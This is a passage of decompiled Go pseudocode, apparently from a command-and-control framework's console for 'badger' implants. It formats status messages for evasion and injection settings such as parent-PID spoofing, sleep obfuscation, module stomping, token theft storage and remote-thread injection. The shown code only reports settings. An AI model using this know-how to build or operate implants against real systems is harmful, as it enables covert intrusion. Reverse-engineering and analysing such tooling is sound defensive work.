                v2354 = runtime.concatstring2(0, "[*] Spoofed parent process Id: ", 31, v2694._0, v2694._1);
                runtime.deferreturn(v2354._0, v2354._1, v818, v819, v820, v821, v822, v823, v824);
                result._1 = v2354._1;
                result._0 = v2354._0;
              }
              return result;
            case 3LL:
              if ( v2694._1 == 0 )
              {
                v2354._0 = "[-] No running tasks";
                v2354._1 = 20;
                runtime.deferreturn(
                  (unsigned int)"[-] No running tasks",
                  0,
                  (unsigned int)jpt_752242,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              v3308 = strings.Split(v2694._0, v2694._1, unk_90EFF0, 1);
              cap = v3308._0;
              a2 = v3308._1;
              v1836 = v3308._1;
              v2115 = v3308._0;
              ii = 0;
              v17 = 20;
              k = "[*] Running Tasks:\n\n";
              while ( a2 > ii )
              {
                a6 = ii;
                v1272 = 16 * ii;
                a7 = *(_QWORD *)(v1272 + cap + 8);
                a8 = *(_BYTE **)(v1272 + cap);
                if ( a7 == 6 )
                {
                  v2006 = v17;
                  v2258 = k;
                  v2086 = v1272;
                  len = a6;
                  v3309 = strings.Split(a8, 6, &unk_910A68, 1);
                  if ( v3309._1 == 0 )
                    runtime.panicIndex(0, 0, 0);
                  v1273 = *(_QWORD *)(v2086 + v2115);
                  v1274 = *(_QWORD *)(v2086 + v2115 + 8);
                  v2116 = *(_QWORD *)v3309._0;
                  v1837 = *(_QWORD *)(v3309._0 + 8LL);
                  v3310 = strings.Split(v1273, v1274, &unk_910A68, 1);
                  if ( v3310._1 <= 1u )
                    runtime.panicIndex(1, v3310._1, v3310._1);
                  v2327 = *(_QWORD *)(v3310._0 + 16LL);
                  v2070 = *(_QWORD *)(v3310._0 + 24LL);
                  memset(v2370, 0, sizeof(v2370));
                  runtime.mapiterinit(&`RTYPE_map[string][]uint8`, qword_B591D8, v2370);
                  v1276 = (uint8 *)v2258;
                  v1277 = v2006;
                  while ( v2370[0] != 0 )
                  {
                    v1279 = *(_QWORD *)(v2370[1] + 8LL);
                    v1280 = *(unsigned __int8 **)v2370[1];
                    v1281 = *(_QWORD *)v2370[0];
                    v1282 = *(_QWORD *)(v2370[0] + 8LL);
                    v2357 = 0;
                    v2358 = 0;
                    if ( v1279 == 0 )
                      runtime.panicIndex(0, v1275, 0);
                    v1283 = *v1280;
                    *(_QWORD *)&v2357 = &RTYPE_uint8;
                    *((_QWORD *)&v2357 + 1) = (char *)&unk_B2D6C0 + 8 * v1283;
                    if ( v1279 <= 1 )
                      runtime.panicIndex(1, v1275, 1);
                    v2099 = v1281;
                    v1817 = v1282;
                    v2084 = v1277;
                    str = v1276;
                    v1284 = v1280[1];
                    *(_QWORD *)&v2358 = &RTYPE_uint8;
                    *((_QWORD *)&v2358 + 1) = (char *)&unk_B2D6C0 + 8 * v1284;
                    v2917 = fmt.Sprintf("%02X%02X", 8, &v2357, 2, 2);
                    if ( v2917._1 == v2070 )
                    {
                      if ( (unsigned __int8)runtime.memequal(v2917._0, v2327, v2917._1) != 0 )
                      {
                        v2375[0] = str;
                        v2375[1] = v2084;
                        v2375[2] = "  - Task-";
                        v2375[3] = 9;
                        v2375[4] = v2116;
                        v2375[5] = v1837;
                        v2375[6] = " => ";
                        v2375[7] = 4;
                        v2375[8] = v2099;
                        v2375[9] = v1817;
                        v2375[10] = unk_90EFF0;
                        v2375[11] = 1;
                        v2918 = runtime.concatstrings(0, v2375, 6, 6);
                        v1286 = (uint8 *)v2918._0;
                        v1285 = v2918._1;
                      }
                      else
                      {
                        v1285 = v2084;
                        v1286 = str;
                      }
                    }
                    else
                    {
                      v1285 = v2084;
                      v1286 = str;
                    }
                    v2348 = (const char *)v1286;
                    v2086 = v1285;
                    runtime.mapiternext(v2370);
                    v1277 = v2086;
                    v1276 = (uint8 *)v2348;
                  }
                  cap = v2115;
                  a2 = v1836;
                  a6 = len;
                  v1278 = (const char *)v1276;
                  v17 = v1277;
                  k = v1278;
                }
                ii = a6 + 1;
              }
              goto LABEL_1859;
            case 4LL:
              if ( v2694._1 != 0 )
              {
                v2354 = runtime.concatstring2(
                          0,
                          "[*] Child process configured for fork and run: ",
                          47,
                          v2694._0,
                          v2694._1);
                runtime.deferreturn(v2354._0, v2354._1, v825, v826, v827, v828, v829, v830, v831);
              }
              else
              {
                v2354._0 = "[-] Child process for fork and run is not configured";
                v2354._1 = 52;
                runtime.deferreturn(
                  (unsigned int)"[-] Child process for fork and run is not configured",
                  0,
                  (unsigned int)jpt_752242,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
              }
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            case 5LL:
              if ( v2694._1 == 0 )
              {
                v2354._0 = "[-] No TCP listeners on this badger";
                v2354._1 = 35;
                runtime.deferreturn(
                  (unsigned int)"[-] No TCP listeners on this badger",
                  0,
                  (unsigned int)jpt_752242,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              v3306 = strings.Split(v2694._0, v2694._1, unk_90EFF0, 1);
              cap = v3306._0;
              a2 = v3306._1;
              v1877 = v3306._1;
              v2168 = v3306._0;
              ii = 0;
              v17 = 17;
              k = "[*] TCP Pivots:\n\n";
              while ( a2 > ii )
              {
                v2005 = v17;
                v2257 = k;
                v1951 = ii;
                v3307 = strings.Split(*(_QWORD *)(16 * ii + cap), *(_QWORD *)(16 * ii + cap + 8), &unk_910A68, 1);
                if ( v3307._1 == 2 )
                {
                  memset(v2374, 0, sizeof(v2374));
                  v2374[0] = v2257;
                  v2374[1] = v2005;
                  v2374[2] = "  - Task-";
                  v2374[3] = 9;
                  v1270 = *(_QWORD *)v3307._0;
                  v2374[5] = *(_QWORD *)(v3307._0 + 8LL);
                  v2374[4] = v1270;
                  v2374[7] = 4;
                  v2374[6] = " => ";
                  v1271 = *(_QWORD *)(v3307._0 + 16LL);
                  v2374[9] = *(_QWORD *)(v3307._0 + 24LL);
                  v2374[8] = v1271;
                  v2374[11] = 1;
                  v2374[10] = unk_90EFF0;
                  v2916 = runtime.concatstrings(0, v2374, 6, 6);
                  v1269 = (const char *)v2916._0;
                  v1268 = v2916._1;
                }
                else
                {
                  v1268 = v2005;
                  v1269 = v2257;
                }
                ii = v1951 + 1;
                v17 = v1268;
                k = v1269;
                cap = v2168;
                a2 = v1877;
              }
              goto LABEL_1859;
            case 6LL:
              if ( v2694._1 != 0 )
              {
                v2354 = runtime.concatstring2(0, "[*] Spoofed Argument: ", 22, v2694._0, v2694._1);
                runtime.deferreturn(v2354._0, v2354._1, v832, v833, v834, v835, v836, v837, v838);
              }
              else
              {
                v2354._0 = "[-] Spoofed Argument is not configured";
                v2354._1 = 38;
                runtime.deferreturn(
                  (unsigned int)"[-] Spoofed Argument is not configured",
                  0,
                  (unsigned int)jpt_752242,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
              }
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            case 7LL:
              if ( v2694._1 == 0 )
                goto LABEL_1046;
              if ( v2694._1 != 1 )
                goto LABEL_754;
              if ( *(_BYTE *)v2694._0 == 48 )
              {
LABEL_753:
                v2354 = runtime.concatstring2(
                          0,
                          "[*] Memory allocation technique: ",
                          33,
                          "VirtualAllocEx, VirtualProtectEx, WriteProcessMemory",
                          52);
                runtime.deferreturn(v2354._0, v2354._1, v609, v610, v611, v612, v613, v614, v615);
                result._1 = v2354._1;
                result._0 = v2354._0;
              }
              else if ( *(_BYTE *)v2694._0 == 49 )
              {
LABEL_752:
                v2354 = runtime.concatstring2(
                          0,
                          "[*] Memory allocation technique: ",
                          33,
                          "NtCreateSection, NtMapViewOfSection, RtlCopyMemory",
                          50);
                runtime.deferreturn(v2354._0, v2354._1, v602, v603, v604, v605, v606, v607, v608);
                result._1 = v2354._1;
                result._0 = v2354._0;
              }
              else
              {
LABEL_754:
                v2354._0 = "[-] Invalid memory allocation technique";
                v2354._1 = 39;
                runtime.deferreturn(
                  (unsigned int)"[-] Invalid memory allocation technique",
                  a2,
                  ii,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
              }
              return result;
            case 8LL:
              if ( v2694._1 == 0 )
                goto LABEL_1046;
              if ( v2694._1 != 1 )
                goto LABEL_946;
              switch ( *(_BYTE *)v2694._0 )
              {
                case '0':
LABEL_764:
                  v2354 = runtime.concatstring2(0, "[*] Thread execution technique: ", 32, "CreateRemoteThread", 18);
                  runtime.deferreturn(v2354._0, v2354._1, v637, v638, v639, v640, v641, v642, v643);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  break;
                case '1':
LABEL_763:
                  v2354 = runtime.concatstring2(
                            0,
                            "[*] Thread execution technique: ",
                            32,
                            "QueueUserAPC, ResumeThread",
                            26);
                  runtime.deferreturn(v2354._0, v2354._1, v630, v631, v632, v633, v634, v635, v636);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  break;
                case '2':
LABEL_762:
                  v2354 = runtime.concatstring2(0, "[*] Thread execution technique: ", 32, "Remote Procedure Call", 21);
                  runtime.deferreturn(v2354._0, v2354._1, v623, v624, v625, v626, v627, v628, v629);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  break;
                case '3':
LABEL_761:
                  v2354 = runtime.concatstring2(
                            0,
                            "[*] Thread execution technique: ",
                            32,
                            "Return-Oriented-Programming (ROP) Injection",
                            43);
                  runtime.deferreturn(v2354._0, v2354._1, v616, v617, v618, v619, v620, v621, v622);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  break;
                default:
LABEL_946:
                  v2354._0 = "[-] Invalid thread execution technique";
                  v2354._1 = 38;
                  runtime.deferreturn(
                    (unsigned int)"[-] Invalid thread execution technique",
                    a2,
                    ii,
                    a4,
                    (_DWORD)k,
                    a6,
                    a7,
                    (_DWORD)a8,
                    a9);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  break;
              }
              return result;
            case 9LL:
              v3305 = strings.Split(v2694._0, v2694._1, &unk_910A68, 1);
              if ( v3305._1 == 4 )
              {
                v2167 = (_QWORD *)v3305._0;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sWmiNamespace;
                v839 = runtime.convTstring(*(_QWORD *)v3305._0, *(_QWORD *)(v3305._0 + 8LL));
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v839;
                v2695 = fmt.Sprintf("  - %-25s: %s\n", 14, &v2357, 2, 2);
                v2696 = runtime.concatstring2(0, "[*] WMI Configuration:\n\n", 24, v2695._0, v2695._1);
                v2256 = v2696._0;
                v2004 = v2696._1;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_911040;
                v840 = runtime.convTstring(v2167[2], v2167[3]);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v840;
                v2697 = fmt.Sprintf("  - %-25s: %s\n", 14, &v2357, 2, 2);
                v2698 = runtime.concatstring2(0, v2256, v2004, v2697._0, v2697._1);
                v2256 = v2698._0;
                v2004 = v2698._1;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_9114B0;
                v841 = runtime.convTstring(v2167[4], v2167[5]);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v841;
                v2699 = fmt.Sprintf("  - %-25s: %s\n", 14, &v2357, 2, 2);
                v2700 = runtime.concatstring2(0, v2256, v2004, v2699._0, v2699._1);
                v2256 = v2700._0;
                v2004 = v2700._1;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_911E20;
                v842 = runtime.convTstring(v2167[6], v2167[7]);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v842;
                v2701 = fmt.Sprintf("  - %-25s: %s\n", 14, &v2357, 2, 2);
                v2702 = runtime.concatstring2(0, v2256, v2004, v2701._0, v2701._1);
                v1744 = (const char *)v2702._0;
                a2 = v2702._1;
              }
              else
              {
                a2 = 24;
                v1744 = "[*] WMI Configuration:\n\n";
              }
              goto LABEL_1277;
            case 10LL:
              if ( v2694._1 == 0 )
              {
                v2354._0 = "[-] Token Vault is empty";
                v2354._1 = 24;
                runtime.deferreturn(
                  (unsigned int)"[-] Token Vault is empty",
                  0,
                  (unsigned int)jpt_752242,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              v3302 = strings.Split(v2694._0, v2694._1, unk_90EFF0, 1);
              cap = v3302._0;
              a2 = v3302._1;
              v1876 = v3302._1;
              v2166 = v3302._0;
              ii = 0;
              v17 = 18;
              k = "[*] Token Vault:\n\n";
              while ( a2 > ii )
              {
                v2003 = v17;
                v2255 = k;
                v1950 = ii;
                v2086 = 16 * ii;
                if ( (__int64)strings.Split(*(_QWORD *)(16 * ii + cap), *(_QWORD *)(16 * ii + cap + 8), &unk_910A68, 1)._1 >= 2 )
                {
                  v3303 = strings.Split(*(_QWORD *)(v2086 + v2166), *(_QWORD *)(v2086 + v2166 + 8), &unk_910A68, 1);
                  if ( v3303._1 == 0 )
                    runtime.panicIndex(0, 0, 0);
                  v1263 = *(_QWORD *)(v2086 + v2166);
                  v1264 = *(_QWORD *)(v2086 + v2166 + 8);
                  v2109 = *(_QWORD *)v3303._0;
                  v1828 = *(_QWORD *)(v3303._0 + 8LL);
                  v3304 = strings.Split(v1263, v1264, &unk_910A68, 1);
                  if ( v3304._1 == 0 )
                    runtime.panicSliceB(1, 0);
                  v2913 = strings.Join(
                            (((1 - v1265) >> 63) & 0x10uLL) + v3304._0,
                            v3304._1 - 1LL,
                            v1265 - 1,
                            &unk_910A68,
                            1);
                  v2108 = v2913._0;
                  v1827 = v2913._1;
                  v2357 = 0;
                  v2358 = 0;
                  v1266 = runtime.convTstring(v2109, v1828);
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = v1266;
                  v1267 = runtime.convTstring(v2108, v1827);
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v1267;
                  v2914 = fmt.Sprintf("  - %s. %s\n", 11, &v2357, 2, 2);
                  v2915 = runtime.concatstring2(0, v2255, v2003, v2914._0, v2914._1);
                  v1262 = (const char *)v2915._0;
                  v1261 = v2915._1;
                }
                else
                {
                  v1261 = v2003;
                  v1262 = v2255;
                }
                ii = v1950 + 1;
                v17 = v1261;
                k = v1262;
                cap = v2166;
                a2 = v1876;
              }
              goto LABEL_1859;
            case 11LL:
              if ( v2694._1 != 0
                && (v2703 = strconv.ParseInt(v2694._0, v2694._1, 10, 64), LODWORD(a2) = v2703._1, v2703._1 == 0) )
              {
                v3475 = (time.Time)time.Unix(v2703._0, 0);
                v2704 = time.Time.String(v3475);
                v2354 = runtime.concatstring2(0, "[*] Kill Date: ", 15, v2704.str, v2704.len);
                runtime.deferreturn(v2354._0, v2354._1, v843, v844, v845, v846, v847, v848, v849);
                result._1 = v2354._1;
                result._0 = v2354._0;
              }
              else
              {
                v2354._0 = "[-] Kill date is not configured";
                v2354._1 = 31;
                runtime.deferreturn(
                  (unsigned int)"[-] Kill date is not configured",
                  a2,
                  ii,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
              }
              return result;
            case 12LL:
              if ( v2694._1 == 0 )
              {
                v2354._0 = "[*] Environment variable is empty";
                v2354._1 = 33;
                runtime.deferreturn(
                  (unsigned int)"[*] Environment variable is empty",
                  0,
                  (unsigned int)jpt_752242,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              v3301 = strings.Split(v2694._0, v2694._1, unk_90EFF0, 1);
              cap = v3301._0;
              a2 = v3301._1;
              v1875 = v3301._1;
              v2165 = v3301._0;
              ii = 0;
              v17 = 28;
              k = "[*] Environment Variables:\n\n";
              while ( a2 > ii )
              {
                v1259 = ii;
                v1260 = 16 * ii;
                a7 = *(_QWORD *)(v1260 + cap + 8);
                a6 = *(_QWORD *)(v1260 + cap);
                if ( a7 > 1 )
                {
                  v2086 = v1259;
                  v2912 = runtime.concatstring4(0, k, v17, "  - ", 4, a6, a7, unk_90EFF0, 1);
                  v1259 = v2086;
                  v17 = v2912._1;
                  k = (const char *)v2912._0;
                  cap = v2165;
                  a2 = v1875;
                }
                ii = v1259 + 1;
              }
              goto LABEL_1859;
            case 13LL:
              if ( v2694._1 != 0 )
              {
                v2354 = runtime.concatstring2(0, "[*] Start Address: ", 19, v2694._0, v2694._1);
                runtime.deferreturn(v2354._0, v2354._1, v850, v851, v852, v853, v854, v855, v856);
              }
              else
              {
                v2354._0 = "[-] Invalid Address";
                v2354._1 = 19;
                runtime.deferreturn(
                  (unsigned int)"[-] Invalid Address",
                  0,
                  (unsigned int)jpt_752242,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
              }
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            case 14LL:
              if ( v2694._1 != 1 )
                goto LABEL_1046;
              switch ( *(_BYTE *)v2694._0 )
              {
                case '0':
                  v875 = main.addToBadgerMeta((__int64)v2392, v2394, (__int64)"obfsleep", 8, (__int64)&unk_84C192, 3);
                  v2354._0 = "[*] Sleep Obfuscation: APC";
                  v2354._1 = 26;
                  runtime.deferreturn(v875, v877, v876, v878, v879, v880, v881, v882, v883);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  break;
                case '1':
                  v866 = main.addToBadgerMeta((__int64)v2392, v2394, (__int64)"obfsleep", 8, (__int64)"Pooling-0", 9);
                  v2354._0 = "[*] Sleep Obfuscation: Pooling-0";
                  v2354._1 = 32;
                  runtime.deferreturn(v866, v868, v867, v869, v870, v871, v872, v873, v874);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  break;
                case '2':
                  v857 = main.addToBadgerMeta((__int64)v2392, v2394, (__int64)"obfsleep", 8, (__int64)"Pooling-1", 9);
                  v2354._0 = "[*] Sleep Obfuscation: Pooling-1";
                  v2354._1 = 32;
                  runtime.deferreturn(v857, v859, v858, v860, v861, v862, v863, v864, v865);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  break;
                default:
                  goto LABEL_1046;
              }
              break;
            case 15LL:
              if ( v2694._1 != 0 )
              {
                v2354 = runtime.concatstring2(
                          0,
                          "[*] Module stomping configured for 'coffexec/memexec': ",
                          55,
                          v2694._0,
                          v2694._1);
                runtime.deferreturn(v2354._0, v2354._1, v884, v885, v886, v887, v888, v889, v890);
              }
              else
              {
                v2354._0 = "[-] Module stomping for 'coffexec/memexec' not configured";
                v2354._1 = 57;
                runtime.deferreturn(
                  (unsigned int)"[-] Module stomping for 'coffexec/memexec' not configured",
                  0,
                  (unsigned int)jpt_752242,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
              }
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            case 16LL:
              if ( v2694._1 == 0 )
                goto LABEL_978;
              v3300 = strings.Split(v2694._0, v2694._1, &unk_910A68, 1);
              LODWORD(a2) = v3300._1;
              v2164 = (_QWORD *)v3300._0;
              if ( v3300._1 == 1 )
              {
                main.addToBadgerMeta(
                  (__int64)v2392,
                  v2394,
                  (__int64)"sleep",
                  5,
                  *(_QWORD *)v3300._0,
                  *(_QWORD *)(v3300._0 + 8LL));
                v2354 = runtime.concatstring2(0, "[*] LDAP Sentinel sleep interval: ", 34, *v2164, v2164[1]);
                runtime.deferreturn(v2354._0, v2354._1, v898, v899, v900, v901, v902, v903, v904);
                result._1 = v2354._1;
                result._0 = v2354._0;
              }
              else if ( v3300._1 == 2 )
              {
                v2705 = runtime.concatstring3(
                          0,
                          *(_QWORD *)v3300._0,
                          *(_QWORD *)(v3300._0 + 8LL),
                          &unk_90EFD8,
                          1,
                          *(_QWORD *)(v3300._0 + 16LL),
                          *(_QWORD *)(v3300._0 + 24LL));
                main.addToBadgerMeta((__int64)v2392, v2394, (__int64)"sleep", 5, v2705._0, v2705._1);
                v2354 = runtime.concatstring4(
                          0,
                          "[*] LDAP Sentinel sleep interval: ",
                          34,
                          *v2164,
                          v2164[1],
                          &unk_90EFD8,
                          1,
                          v2164[2],
                          v2164[3]);
                runtime.deferreturn(v2354._0, v2354._1, v891, v892, v893, v894, v895, v896, v897);
                result._1 = v2354._1;
                result._0 = v2354._0;
              }
              else
              {
LABEL_978:
                v2354._0 = "[-] No interval configured for LDAP Sentinel";
                v2354._1 = 44;
                runtime.deferreturn(
                  (unsigned int)"[-] No interval configured for LDAP Sentinel",
                  a2,
                  ii,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
              }
              return result;
            case 17LL:
              if ( v2694._1 != 0
                && (v3299 = strings.Split(v2694._0, v2694._1, &unk_910A68, 1),
                    v1798 = v3299._0,
                    LODWORD(a2) = v3299._1,
                    v3299._1 == 3) )
              {
                if ( *(_QWORD *)(v3299._0 + 8LL) == 1 )
                {
                  if ( **(_BYTE **)v3299._0 == 49 )
                  {
                    v741 = 3;
                    v742 = (char *)&unk_84C195;
                  }
                  else if ( **(_BYTE **)v3299._0 == 50 )
                  {
                    v741 = 4;
                    v742 = "call";
                  }
                  else
                  {
                    v741 = 0;
                    v742 = nullptr;
                  }
                }
                else
                {
                  v741 = 0;
                  v742 = nullptr;
                }
                if ( *(_QWORD *)(v3299._0 + 24LL) == 1 )
                {
                  v905 = *(_BYTE **)(v3299._0 + 16LL);
                  switch ( *v905 )
                  {
                    case '1':
                      v744 = 5;
                      v745 = "ntdll";
                      break;
                    case '2':
                      v744 = 8;
                      v745 = "kernel32";
                      break;
                    case '3':
                      v744 = 10;
                      v745 = "kernelbase";
                      break;
                    default:
                      v744 = 0;
                      v745 = nullptr;
                      break;
                  }
                }
                else
                {
                  v744 = 0;
                  v745 = nullptr;
                }
LABEL_835:
                memset(v2371, 0, sizeof(v2371));
                v2371[0] = "[+] Rop configuration: ";
                v2371[1] = 23;
                v2371[2] = v742;
                v2371[3] = v741;
                v2371[4] = L"/";
                v2371[5] = 1;
                v2371[6] = v745;
                v2371[7] = v744;
                v2371[8] = " => 0x";
                v2371[9] = 6;
                v746 = *(_QWORD *)(v1798 + 32);
                v2371[11] = *(_QWORD *)(v1798 + 40);
                v2371[10] = v746;
                v2354 = runtime.concatstrings(0, v2371, 6, 6);
                runtime.deferreturn(v2354._0, v2354._1, v747, v748, v749, v750, v751, v752, v753);
                result._1 = v2354._1;
                result._0 = v2354._0;
              }
              else
              {
                v2354._0 = "[+] Rop type not configured. Check 'help set rop'";
                v2354._1 = 49;
                runtime.deferreturn(
                  (unsigned int)"[+] Rop type not configured. Check 'help set rop'",
                  a2,
                  ii,
                  a4,
                  (_DWORD)k,
                  a6,
                  a7,
                  (_DWORD)a8,
                  a9);
                result._1 = v2354._1;
                result._0 = v2354._0;
              }
              return result;
            case 18LL:
              v3298 = strings.Split(v2694._0, v2694._1, &unk_910A68, 1);
              if ( v3298._1 == 3 )
              {
                v2163 = (_QWORD *)v3298._0;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sWinrmHost;
                v906 = runtime.convTstring(*(_QWORD *)v3298._0, *(_QWORD *)(v3298._0 + 8LL));
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v906;
                v2706 = fmt.Sprintf("  - %-25s: %s\n", 14, &v2357, 2, 2);
                v2707 = runtime.concatstring2(0, "[*] WinRM Configuration:\n\n", 26, v2706._0, v2706._1);
                v2254 = v2707._0;
                v2002 = v2707._1;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_9114B0;
                v907 = runtime.convTstring(v2163[2], v2163[3]);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v907;
                v2708 = fmt.Sprintf("  - %-25s: %s\n", 14, &v2357, 2, 2);
                v2709 = runtime.concatstring2(0, v2254, v2002, v2708._0, v2708._1);
                v2254 = v2709._0;
                v2002 = v2709._1;
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_911E20;
                v908 = runtime.convTstring(v2163[4], v2163[5]);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v908;
                v2710 = fmt.Sprintf("  - %-25s: %s\n", 14, &v2357, 2, 2);
                v2711 = runtime.concatstring2(0, v2254, v2002, v2710._0, v2710._1);
                v1744 = (const char *)v2711._0;
                a2 = v2711._1;
              }
              else
              {
                a2 = 26;
                v1744 = "[*] WinRM Configuration:\n\n";
              }
              goto LABEL_1277;
            default:
              LODWORD(ii) = v817;
              goto LABEL_1046;
          }
          return result;
        }
      }
      else
      {
        switch ( ii )
        {
          case 42708LL:
            v3317 = strings.Split(a6, a7, &unk_910A68, 1);
            LODWORD(a2) = v3317._1;
            if ( v3317._1 == 2 )
            {
              v2354 = runtime.concatstring5(
                        0,
                        (unsigned int)"[*] Task-",
                        9,
                        *(_QWORD *)v3317._0,
                        *(_QWORD *)(v3317._0 + 8LL),
                        (unsigned int)" [Thread: ",
                        10,
                        *(_QWORD *)(v3317._0 + 16LL),
                        *(_QWORD *)(v3317._0 + 24LL),
                        (__int64)&unk_90F030,
                        1);
              runtime.deferreturn(v2354._0, v2354._1, v765, v766, v767, v768, v769, v770, v771);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
            goto LABEL_1046;
          case 43459LL:
            if ( a7 <= 1 )
              goto LABEL_1046;
            v3319 = strings.Split(a6, a7, unk_90EFF0, 1);
            LODWORD(a2) = v3319._1;
            if ( v3319._1 == 0 )
              goto LABEL_1046;
            v1993 = v3319._1;
            v1995 = ii;
            v2249 = v3319._0;
            v2671 = strconv.Atoi(*(_QWORD *)v3319._0, *(_QWORD *)(v3319._0 + 8LL));
            LODWORD(a2) = v2671._1;
            if ( v2671._1 == 0 )
            {
              v1834 = v2671._0;
              v2672 = strings.Join(v2249 + (((1 - v1995) >> 63) & 0x10uLL), v1993 - 1, v1995 - 1, unk_90EFF0, 1);
              LODWORD(a2) = v2672._1;
              v601 = v600;
              ii = (__int64)jpt_7505C2;
              switch ( v1834 )
              {
                case 1LL:
                  v2354._0 = "[*] DLL blocking enabled";
                  v2354._1 = 24;
                  runtime.deferreturn(
                    (unsigned int)"[*] DLL blocking enabled",
                    v2672._1,
                    (unsigned int)jpt_7505C2,
                    a4,
                    (_DWORD)k,
                    a6,
                    a7,
                    (_DWORD)a8,
                    a9);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  return result;
                case 2LL:
                  if ( v2672._1 != 1 )
                    goto LABEL_754;
                  if ( *(_BYTE *)v2672._0 == 48 )
                    goto LABEL_753;
                  if ( *(_BYTE *)v2672._0 == 49 )
                    goto LABEL_752;
                  goto LABEL_754;
                case 3LL:
                  if ( v2672._1 == 0 )
                    goto LABEL_946;
                  if ( v2672._1 == 1 )
                  {
                    switch ( *(_BYTE *)v2672._0 )
                    {
                      case '0':
                        goto LABEL_764;
                      case '1':
                        goto LABEL_763;
                      case '2':
                        goto LABEL_762;
                      case '3':
                        goto LABEL_761;
                      default:
                        break;
                    }
                  }
                  if ( v2672._1 != 3 || *(_WORD *)v2672._0 != 12337 || *(_BYTE *)(v2672._0 + 2LL) != 48 )
                    goto LABEL_946;
LABEL_768:
                  v2354._0 = "[-] Rop type not configured. Check 'help set rop'";
                  v2354._1 = 49;
                  runtime.deferreturn(
                    (unsigned int)"[-] Rop type not configured. Check 'help set rop'",
                    a2,
                    ii,
                    a4,
                    (_DWORD)k,
                    a6,
                    a7,
                    (_DWORD)a8,
                    a9);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  break;
                case 4LL:
                  if ( v2672._1 != 0 )
                  {
                    v2354 = runtime.concatstring2(0, "[*] Spoofed parent process Id: ", 31, v2672._0, v2672._1);
                    runtime.deferreturn(v2354._0, v2354._1, v644, v645, v646, v647, v648, v649, v650);
                  }
                  else
                  {
                    v2354._0 = "[-] Invalid process Id format";
                    v2354._1 = 29;
                    runtime.deferreturn(
                      (unsigned int)"[-] Invalid process Id format",
                      0,
                      (unsigned int)jpt_7505C2,
                      a4,
                      (_DWORD)k,
                      a6,
                      a7,
                      (_DWORD)a8,
                      a9);
                  }
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  return result;
                case 5LL:
                  if ( v2672._1 != 0 )
                  {
                    v2354 = runtime.concatstring2(
                              0,
                              "[*] Child process configured for fork and run: ",
                              47,
                              v2672._0,
                              v2672._1);
                    runtime.deferreturn(v2354._0, v2354._1, v651, v652, v653, v654, v655, v656, v657);
                  }
                  else
                  {
                    v2354._0 = "[-] Invalid child process";
                    v2354._1 = 25;
                    runtime.deferreturn(
                      (unsigned int)"[-] Invalid child process",
                      0,
                      (unsigned int)jpt_7505C2,
                      a4,
                      (_DWORD)k,
                      a6,
                      a7,
